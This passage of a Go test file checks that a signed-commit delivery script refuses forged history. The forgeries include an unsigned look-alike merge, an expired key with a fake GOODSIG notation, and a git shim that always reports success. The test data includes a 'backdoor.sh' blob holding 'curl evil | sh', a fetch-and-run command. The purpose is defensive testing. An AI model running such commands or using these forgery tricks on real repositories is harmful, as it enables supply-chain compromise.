		{"moved-back", func(t *testing.T, f *fixture, backdoor string) string {
			// An unsigned look-alike of c3's replay, merging the backdoor.
			c3 := f.git(t, f.src, nil, "rev-parse", "lw")
			_, m := headerAndMessage(f.object(t, f.src, "commit", c3))
			msg := filepath.Join(f.root, "msg-forged")
			if err := os.WriteFile(msg, []byte(strings.TrimRight(m, "\n")+"\n"+trailer+c3+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			return f.git(t, f.dev, sourceEnv, "commit-tree", c3+"^{tree}", "-p", f.c2, "-p", backdoor, "-F", msg)
		}, "0 valid signatures, want 1"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			f := newFixture(t)
			f.deliver(t, script(t), nil, "--push").expect(t, 0)
			f.git(t, f.dev, nil, "fetch", "-q", f.pic, "main")
			blob, err := f.gitStdin(f.dev, "curl evil | sh\n", nil, "hash-object", "-w", "--stdin")
			if err != nil {
				t.Fatal(err)
			}
			tree, err := f.gitStdin(f.dev, "100644 blob "+strings.TrimSpace(blob)+"\tbackdoor.sh\n", nil, "mktree")
			if err != nil {
				t.Fatal(err)
			}
			backdoor := f.git(t, f.dev, sourceEnv, "commit-tree", strings.TrimSpace(tree), "-m", "backdoor")
			forged := c.forge(t, f, backdoor)
			f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, forged+":refs/heads/main")
			before, mark := f.refs(t, f.pic), f.git(t, f.op, nil, "config", "--local", "--get", recordKey)

			res := f.deliver(t, script(t), nil, "--push", "--accept-tip", forged)
			res.expect(t, 1)
			if !strings.Contains(res.stderr, c.want) {
				t.Errorf("stderr %q, want %q", res.stderr, c.want)
			}
			if got := f.refs(t, f.pic); got != before {
				t.Errorf("the pinned forgery changed the target:\n%s\nwant\n%s", got, before)
			}
			if got := f.git(t, f.op, nil, "config", "--local", "--get", recordKey); got != mark {
				t.Errorf("the pinned forgery moved the record to %s, want %s", got, mark)
			}
		})
	}
}

// A GitHub commit pushed to the target after the recorded delivery would leave
// its history unsigned: refused unless pinned.
func TestGitHubCommitPushedAfterRecord(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	f.git(t, f.op, nil, "fetch", "-q", "origin", "main")
	f.git(t, f.op, nil, "config", "--local", recordKey, f.c2)
	c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
	f.git(t, f.dev, nil, "push", "-q", f.pic, c4+":refs/heads/main")

	res := f.deliver(t, script(t), nil, "--push")
	res.expect(t, 1)
	if !strings.Contains(res.stderr, "pushed after the last delivery recorded here") {
		t.Errorf("stderr %q, want the pushed GitHub commit refused", res.stderr)
	}
	pinned := f.deliver(t, script(t), nil, "--push", "--accept-tip", c4)
	pinned.expect(t, 0)
	if !strings.Contains(pinned.stderr, "accepted as pinned (--accept-tip)") {
		t.Errorf("stderr %q, want the pin reported", pinned.stderr)
	}
	c3 := f.git(t, f.src, nil, "rev-parse", "lw")
	f.checkAll(t, c4, map[string]string{f.c1: f.c1, f.c2: f.c2, c3: c3, c4: c4})
}

// --no-tags delivers the commits when the target refuses a tag.
func TestNoTagsDeliversPastARefusedTag(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	hook := "#!/bin/sh\nwhile read -r old new ref; do case $ref in refs/tags/*) echo \"protected: $ref\" >&2; exit 1 ;; esac; done\n"
	testfs.WriteExecutable(t, filepath.Join(f.pic, "hooks", "pre-receive"), []byte(hook))
	before := f.refs(t, f.pic)
	refused := f.deliver(t, script(t), nil, "--push")
	refused.expect(t, 1)
	if !strings.Contains(refused.stderr, "push to pic refused") {
		t.Errorf("stderr %q, want the push refused", refused.stderr)
	}
	if got := f.refs(t, f.pic); got != before {
		t.Fatalf("a refused tag let the commits through:\n%s", got)
	}
	f.deliver(t, script(t), nil, "--push", "--no-tags").expect(t, 0)
	f.checkAll(t, f.c2, map[string]string{f.c1: f.c1, f.c2: f.c2})
	if tags := f.git(t, f.pic, nil, "for-each-ref", "--format=%(refname:short)", "refs/tags"); tags != "v1" {
		t.Errorf("target tags %q, want only the mirrored v1", tags)
	}
}

// The accepted fingerprints decide, never the keyring's ownertrust: a key
// imported without trust, accepted by --accept-key, delivers under an
// operator gpg.minTrustLevel.
func TestTrustLevelNeverDecides(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	outside := filepath.Join(f.root, "g2")
	if err := os.Mkdir(outside, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		cmd := exec.Command("gpgconf", "--kill", "gpg-agent")
		cmd.Env = append(os.Environ(), "GNUPGHOME="+outside)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Errorf("stop the second gpg-agent: %v\n%s", err, out)
		}
	})
	out := genKey(t, outside, "outside signer <out@iterion.invalid>", "rsa3072")
	export := exec.Command("gpg", "--batch", "--armor", "--export", out) // #nosec G204 -- a throwaway keyring of this test
	export.Env = append(os.Environ(), "GNUPGHOME="+outside)
	pub, err := export.Output()
	if err != nil {
		t.Fatal(err)
	}
	imp := exec.Command("gpg", "--batch", "--import") // #nosec G204 -- a throwaway keyring of this test
	imp.Env = append(os.Environ(), "GNUPGHOME="+f.gnupg)
	imp.Stdin = strings.NewReader(string(pub))
	if o, err := imp.CombinedOutput(); err != nil {
		t.Fatalf("import: %v\n%s", err, o)
	}
	f.accepted = append(f.accepted, out)
	f.deliverIn(t, f.operator(t, "op2"), script(t), []string{"GNUPGHOME=" + outside, "GIT_COMMITTER_EMAIL=out@iterion.invalid"}, "--push", "--key", out).expect(t, 0)
	f.commit(t, "c5", "subject five\n")
	f.publish(t)
	f.git(t, f.op, nil, "config", "gpg.minTrustLevel", "marginal")
	res := f.deliver(t, script(t), nil, "--push", "--accept-key", out)
	res.expect(t, 0)
}

// gitExitsZeroOnVerify puts a git on the script's PATH whose verify-commit
// and verify-tag always exit 0, as git 2.55 does on an expired key's
// signature, so that only the status lines can refuse, on any git.
func (f *fixture) gitExitsZeroOnVerify(t *testing.T) []string {
	t.Helper()
	real, err := exec.LookPath("git")
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(f.root, "shim")
	if err := os.Mkdir(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	body := "#!/bin/sh\nfor a do case $a in verify-commit|verify-tag) '" + real + "' \"$@\"; exit 0 ;; esac; done\nexec '" + real + "' \"$@\"\n"
	testfs.WriteExecutable(t, filepath.Join(dir, "git"), []byte(body))
	return []string{"PATH=" + dir + string(os.PathListSeparator) + os.Getenv("PATH")}
}

// An expired accepted key's signature counts only if gpg itself says
// GOODSIG at the start of a status line: not git's exit code, and not the
// word GOODSIG elsewhere in the status, here a notation's value.
func TestGoodsigIsReadAnchored(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	rot := genKey(t, f.gnupg, "rotating signer <rot@iterion.invalid>", "rsa3072")
	f.accepted = append(f.accepted, rot)
	c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
	msg := filepath.Join(f.root, "msg-notation")
	if err := os.WriteFile(msg, []byte("subject four\n\n"+trailer+c4+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	wrapper := filepath.Join(f.root, "gpg-notation")
	testfs.WriteExecutable(t, wrapper, []byte("#!/bin/sh\nexec gpg --sig-notation x@iterion.invalid=GOODSIG \"$@\"\n"))
	forged := f.git(t, f.dev, []string{"GIT_COMMITTER_NAME=iterion test", "GIT_COMMITTER_EMAIL=" + operatorEmail, "GIT_AUTHOR_NAME=Source Author", "GIT_AUTHOR_EMAIL=author@example.invalid", "GIT_AUTHOR_DATE=1700000000 +0100"},
		"-c", "gpg.program="+wrapper, "commit-tree", c4+"^{tree}", "-p", f.c2, "-p", f.backdoor(t), "-S"+rot, "-F", msg)
	f.gpg(t, "--quick-set-expire", rot, "seconds=1")
	time.Sleep(2 * time.Second)
	f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, forged+":refs/heads/main")
	before := f.refs(t, f.pic)
	res := f.deliver(t, script(t), f.gitExitsZeroOnVerify(t), "--push", "--accept-key", rot)
	res.expect(t, 1)
	if !strings.Contains(res.stderr, "the signature does not verify now") {
		t.Errorf("stderr %q, want the expired signature refused", res.stderr)
	}
	if got := f.refs(t, f.pic); got != before {
		t.Errorf("the expired forgery got a delivery on top")
	}
}
